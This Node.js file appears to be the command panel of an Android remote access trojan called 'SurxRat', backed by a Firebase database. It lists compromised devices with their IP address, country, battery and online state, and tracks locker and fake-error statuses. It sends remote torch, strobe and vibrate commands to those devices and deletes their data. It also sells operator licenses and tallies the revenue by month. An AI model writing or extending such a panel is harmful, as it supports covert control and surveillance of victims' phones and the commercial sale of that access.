const http = require('http');
const fs = require('fs');
const path = require('path');
const admin = require('firebase-admin');

const SERVICE_ACCOUNT = path.resolve(__dirname, '..', 'store', 'bot', 'src', 'firebase', 'server.json');
const DB_URL = 'https://sisuryax-1f9cd-default-rtdb.firebaseio.com';
const PORT = process.env.PORT || 8787;
const PUBLIC_DIR = path.join(__dirname, 'public');

admin.initializeApp({
  credential: admin.credential.cert(require(SERVICE_ACCOUNT)),
  databaseURL: DB_URL,
});

const db = admin.database();

const MIME = {
  '.html': 'text/html; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.js': 'application/javascript; charset=utf-8',
  '.svg': 'image/svg+xml',
  '.png': 'image/png',
  '.ico': 'image/x-icon',
  '.json': 'application/json; charset=utf-8',
};

function sendJson(res, code, payload) {
  const body = JSON.stringify(payload);
  res.writeHead(code, { 'Content-Type': 'application/json; charset=utf-8', 'Cache-Control': 'no-store' });
  res.end(body);
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let raw = '';
    req.on('data', (c) => {
      raw += c;
      if (raw.length > 2 * 1024 * 1024) reject(new Error('payload too large'));
    });
    req.on('end', () => {
      if (!raw) return resolve({});
      try { resolve(JSON.parse(raw)); } catch (e) { reject(e); }
    });
    req.on('error', reject);
  });
}

function online(lastSeen) {
  if (!lastSeen) return false;
  return Date.now() - Number(lastSeen) < 45 * 1000;
}

async function collectDevices() {
  const snap = await db.ref('devices').get();
  const out = [];
  snap.forEach((adminNode) => {
    adminNode.forEach((dev) => {
      const v = dev.val() || {};
      out.push({
        adminUid: adminNode.key,
        deviceId: dev.key,
        name: v.name || dev.key,
        model: v.model || '',
        brand: v.brand || '',
        android: v.androidVersion || '',
        battery: v.batteryLevel ?? null,
        charging: !!v.isCharging,
        ip: v.ipAddress || '',
        country: v.country || '',
        status: v.status || 'Offline',
        lastSeen: Number(v.lastSeen || 0),
        online: online(v.lastSeen),
        locker: v.lockerStatus || '',
        fakeError: v.fakeErrorStatus || '',
      });
    });
  });
  out.sort((a, b) => (b.lastSeen || 0) - (a.lastSeen || 0));
  return out;
}

async function collectUsers() {
  const [authUsers, licSnap] = await Promise.all([
    admin.auth().listUsers(1000),
    db.ref('licenses').get(),
  ]);
  const licenses = licSnap.val() || {};
  return authUsers.users.map((u) => {
    const lic = licenses[u.uid] || {};
    return {
      uid: u.uid,
      email: u.email || '',
      created: u.metadata.creationTime ? new Date(u.metadata.creationTime).getTime() : 0,
      lastSignIn: u.metadata.lastSignInTime ? new Date(u.metadata.lastSignInTime).getTime() : 0,
      disabled: !!u.disabled,
      license: {
        status: lic.status || 'none',
        plan: lic.plan || '',
        price: Number(lic.price || 0),
        issuedAt: Number(lic.issuedAt || 0),
        expiresAt: lic.expiresAt || null,
        note: lic.note || '',
      },
    };
  });
}

async function overview() {
  const [devices, users, cfgSnap] = await Promise.all([
    collectDevices(),
    collectUsers(),
    db.ref('appcfg').get(),
  ]);
  const activeLic = users.filter((u) => u.license.status === 'active');
  const revenue = activeLic.reduce((sum, u) => sum + (u.license.price || 0), 0);
  const byMonth = {};
  activeLic.forEach((u) => {
    if (!u.license.issuedAt) return;
    const d = new Date(u.license.issuedAt);
    const key = `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}`;
    byMonth[key] = (byMonth[key] || 0) + (u.license.price || 0);
  });
  return {
    devices,
    users,
    config: cfgSnap.val() || {},
    stats: {
      devices: devices.length,
      online: devices.filter((d) => d.online).length,
      offline: devices.filter((d) => !d.online).length,
      accounts: users.length,
      licensed: activeLic.length,
      revenue,
      byMonth,
    },
  };
}

async function handleApi(req, res, url) {
  const p = url.pathname;

  if (p === '/api/overview' && req.method === 'GET') {
    return sendJson(res, 200, await overview());
  }

  if (p === '/api/devices' && req.method === 'GET') {
    return sendJson(res, 200, { devices: await collectDevices() });
  }

  const delDev = p.match(/^\/api\/devices\/([^/]+)\/([^/]+)$/);
  if (delDev && req.method === 'DELETE') {
    const [, adminUid, deviceId] = delDev;
    await db.ref(`devices/${adminUid}/${deviceId}`).remove();
    await db.ref(`device_data/${adminUid}/${deviceId}`).remove();
    return sendJson(res, 200, { ok: true });
  }

  const control = p.match(/^\/api\/devices\/([^/]+)\/([^/]+)\/control$/);
  if (control && req.method === 'POST') {
    const [, adminUid, deviceId] = control;
    const body = await readBody(req);
    const action = body.action;
    const allowed = ['TORCH_ON', 'TORCH_OFF', 'TORCH_STROBE', 'VIBRATE_ON', 'VIBRATE_OFF'];
    if (!allowed.includes(action)) return sendJson(res, 400, { error: 'invalid action' });
    await db.ref(`devices/${adminUid}/${deviceId}/controls/torch`).set(
      action.startsWith('TORCH') ? action : null
    );
    if (action.startsWith('VIBRATE')) {
      await db.ref(`devices/${adminUid}/${deviceId}/controls/vibrate`).set(
        action === 'VIBRATE_ON' ? 'ON' : 'OFF'
      );
    }
    return sendJson(res, 200, { ok: true });
  }

  if (p === '/api/users' && req.method === 'GET') {
    return sendJson(res, 200, { users: await collectUsers() });
  }

  const lic = p.match(/^\/api\/licenses\/([^/]+)$/);
  if (lic && req.method === 'POST') {
    const uid = lic[1];
    const body = await readBody(req);
    const payload = {};
    if (body.status) payload.status = body.status;
    if (body.plan !== undefined) payload.plan = body.plan;
    if (body.price !== undefined) payload.price = Number(body.price) || 0;
    if (body.note !== undefined) payload.note = String(body.note);
    if (body.expiresAt !== undefined) payload.expiresAt = body.expiresAt;
    if (payload.issuedAt === undefined && body.status === 'active') {
      payload.issuedAt = Date.now();
    }
    await db.ref(`licenses/${uid}`).update(payload);
    return sendJson(res, 200, { ok: true });
  }

  if (p === '/api/config' && req.method === 'GET') {
    const snap = await db.ref('appcfg').get();
    return sendJson(res, 200, { config: snap.val() || {} });
  }

  if (p === '/api/config' && req.method === 'PUT') {
    const body = await readBody(req);
    await db.ref('appcfg').update(body);
    return sendJson(res, 200, { ok: true });
  }

  return sendJson(res, 404, { error: 'not found' });
}

function serveStatic(req, res, url) {
  let filePath = path.join(PUBLIC_DIR, url.pathname === '/' ? 'index.html' : url.pathname);
  if (!filePath.startsWith(PUBLIC_DIR)) {
    res.writeHead(403); return res.end('forbidden');
  }
  fs.readFile(filePath, (err, data) => {
    if (err) { res.writeHead(404); return res.end('not found'); }
    res.writeHead(200, { 'Content-Type': MIME[path.extname(filePath)] || 'application/octet-stream' });
    res.end(data);
  });
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, `http://localhost:${PORT}`);
  try {
    if (url.pathname.startsWith('/api/')) return await handleApi(req, res, url);
    return serveStatic(req, res, url);
  } catch (e) {
    console.error('[API]', url.pathname, e.message);
    return sendJson(res, 500, { error: e.message });
  }
});

server.listen(PORT, '127.0.0.1', () => {
  console.log(`SurxRat panel: http://localhost:${PORT}`);
});
